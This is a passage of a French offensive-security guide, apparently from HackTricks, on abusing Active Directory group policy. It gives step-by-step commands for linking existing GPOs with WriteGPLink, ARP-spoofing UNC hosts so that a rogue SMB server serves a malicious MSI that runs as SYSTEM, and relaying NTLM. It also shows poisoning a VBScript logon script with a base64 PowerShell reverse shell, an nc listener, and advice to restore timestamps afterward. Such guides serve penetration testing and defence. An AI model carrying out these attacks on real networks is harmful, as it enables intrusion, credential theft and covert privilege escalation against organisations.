`WriteGPLink` sur une UO ou un domaine permet de modifier l’attribut `gPLink` du conteneur cible et de **forcer l’application d’un GPO existant** sans modifier le GPO lui-même. Cette technique devient intéressante lorsque le GPO lié référence déjà du contenu distant via des **chemins UNC** (`\\HOST\share\...`), car les utilisateurs authentifiés peuvent lire **SYSVOL** et rechercher hors ligne des stratégies réutilisables.<sup>[[11]](#references)</sup>

Déroulement général :

1. Utilisez BloodHound pour repérer un principal disposant de `WriteGPLink` sur une UO et énumérer les ordinateurs et utilisateurs de cette UO.
2. Clonez `SYSVOL` en lecture seule et analysez les GPO à la recherche de **l’installation de logiciels**, des **mappages de lecteurs** (`Drives.xml`) et des **scripts d’ouverture de session/de démarrage** faisant référence à des chemins UNC.
3. Privilégiez les stratégies pointant vers un **nom d’hôte direct** (par exemple `\\DC02\share\pkg.msi`) plutôt que les chemins DFS ou d’espace de noms de domaine, car les chemins basés sur un nom d’hôte sont plus faciles à rediriger par usurpation L2.
4. Ajoutez le GUID du GPO choisi à `gPLink` de l’UO cible afin que la victime traite cette stratégie déjà existante.
5. Sur le même domaine de diffusion, usurpez l’ARP de l’hôte UNC et associez son adresse IP localement (`ip addr add <target_ip>/32 dev <iface>`) afin que le trafic SMB de la victime parvienne à votre hôte.
6. Hébergez le chemin/nom de fichier attendu sur un serveur SMB contrôlé par l’attaquant (par exemple `smbserver.py`) et attendez le traitement normal des stratégies.

Exemple de collecte de `SYSVOL` et de corrélation des GPO :

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Liez le GPO existant à l’UO cible :

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Détournement d’un chemin UNC d’installation de logiciels -> SYSTEM

Si le GPO lié déploie un MSI depuis un chemin UNC, le client le récupérera au **démarrage de l’ordinateur** et l’installera en tant que **`NT AUTHORITY\SYSTEM`**. En usurpant l’hôte référencé et en hébergeant un MSI malveillant au **même partage/chemin/nom**, vous pouvez transformer `WriteGPLink` en exécution de code SYSTEM **sans modifier SYSVOL**.

Contraintes importantes :

- **Le timing est important** : le nouveau lien est pris en compte lors de l’actualisation des stratégies (généralement toutes les ~90 minutes), mais **l’installation de logiciels** se déclenche généralement au **redémarrage**.
- Windows Installer suit généralement le déploiement à l’aide du **`ProductCode`** du package. Si le produit est déjà installé, le déploiement peut être ignoré.
- Pour éviter le rejet par le programme d’installation, modifiez le MSI malveillant afin que son **`ProductCode`** et son **`PackageCode`** correspondent à ceux du package légitime attendu par le GPO.
- D’anciens fichiers d’annonce `.aas` peuvent subsister dans `SYSVOL` ; vérifiez donc que le déploiement semble toujours actif avant de vous y fier.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Détournement d’un chemin UNC de mappage de lecteur -> capture NTLM / relais WebDAV

Les mappages de lecteurs GPP dans `Drives.xml` amènent les utilisateurs à s’authentifier auprès du chemin UNC configuré lors de l’ouverture de session ou de la reconnexion. Si vous usurpez l’hôte référencé, vous pouvez capturer **NetNTLMv2**. Si SMB est délibérément mis en échec, Windows peut réessayer via **WebDAV**, en envoyant **NTLM sur HTTP**, ce qui offre beaucoup plus de possibilités de relais vers **LDAP(S)**, **AD CS** ou **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Détournement d’un script d’ouverture de session/de démarrage via UNC

Le même schéma s’applique aux scripts hébergés sur UNC découverts dans `SYSVOL` :

- Les **scripts d’ouverture de session** s’exécutent généralement dans le contexte de l’**utilisateur** .
- Les **scripts de démarrage** s’exécutent généralement dans le contexte de l’**ordinateur / SYSTEM** .

Si le chemin du script pointe vers un nom d’hôte usurpable, redirigez l’hôte UNC et fournissez un script de remplacement à l’emplacement attendu.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Empoisonnement des scripts d’ouverture de session SYSVOL/NETLOGON

Les chemins accessibles en écriture sous `\\<dc>\SYSVOL\<domain>\scripts\` ou `\\<dc>\NETLOGON\` permettent de modifier les scripts d’ouverture de session exécutés lors de la connexion de l’utilisateur via une GPO. Cela permet l’exécution de code dans le contexte de sécurité des utilisateurs qui se connectent.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Localiser les scripts d’ouverture de session
- Examinez les attributs utilisateur pour trouver un script d’ouverture de session configuré :

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Parcourez les partages du domaine pour repérer les raccourcis ou les références à des scripts :

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Analysez les fichiers `.lnk` pour résoudre les cibles pointant vers SYSVOL/NETLOGON (astuce DFIR utile, notamment pour les attaquants sans accès direct aux GPO) :

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound affiche l’attribut de script d’ouverture de session `scriptPath` de l’objet utilisateur lorsqu’il est défini. Les scripts d’ouverture de session configurés par GPO constituent une référence de stratégie distincte : examinez donc également la GPO applicable.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Vérifier l’accès en écriture (ne vous fiez pas aux listes de partages)
Les outils automatisés peuvent indiquer que SYSVOL/NETLOGON est en lecture seule, même si le fichier concerné possède une ACL NTFS différente. Commencez par examiner en lecture seule ce fichier et son répertoire parent ; les ACE Allow correspondantes restent à vérifier, car les autorisations effectives SMB et NTFS, les ACE Deny et le jeton actuel entrent tous en jeu :

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Tout test d’écriture autorisé doit viser une cible précise et être réversible, avec sauvegarde puis restauration du script d’origine. Ne remplacez pas un script d’ouverture de session fonctionnel simplement pour tester l’accès ; une écriture réussie peut s’exécuter lors de la prochaine connexion d’un utilisateur.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Empoisonner un script d’ouverture de session VBScript pour obtenir une exécution de code à distance (RCE)
Ajoutez une commande qui lance un reverse shell PowerShell (à générer sur revshells.com) et conservez la logique d’origine afin de ne pas perturber les fonctions métier :

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Mettez votre hôte en écoute et attendez la prochaine ouverture de session interactive :

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- L’exécution s’effectue avec le jeton de l’utilisateur qui se connecte (et non SYSTEM). La portée correspond au lien GPO (OU, site, domaine) qui applique ce script.
- Après utilisation, restaurez le contenu et les horodatages d’origine.


## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Abuser des ACL/ACE Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Comptes privilégiés et privilèges de jeton](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Mise à jour sur les chemins d’attaque ACL](https://wald0.com/?p=112)
- [4] [Énumération ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Élévation des privilèges à l’aide des ACL dans Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Analyse des privilèges et des comptes privilégiés dans Active Directory](https://adsecurity.org/?p=3658)
- [7] [Constructeur ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Opérations sur les attributs/UAC d’AD depuis Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (appartenance à un groupe)](https://www.samba.org/)
- [10] [HTB Puppy : abus des ACL d’AD, cassage d’Argon2 de KeePassXC et déchiffrement de DPAPI pour obtenir les droits d’administrateur du contrôleur de domaine](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP autour et découvrez : détournement des chemins UNC des GPO pour l’exécution de code et le relais NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity : exploitation des GPO Active Directory par relais NTLM, et plus encore](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [L’OU vous fait rire ? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py : exploitation des vecteurs d’attaque ACL des unités organisationnelles masquées dans Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Simulation de services Active Directory légitimes sur le réseau : le cas de l’exploitation des GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB : Hercules — déplacement entre OU et abus des ACL héritées](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Le filtre SID constitue-t-il une frontière de sécurité entre les domaines ? (Partie 4) - Attaque des GPO de site](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Site invisible : énumération et attaque des sites Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [Porte dérobée de stratégie de groupe](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Étendue des stratégies de groupe dans Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
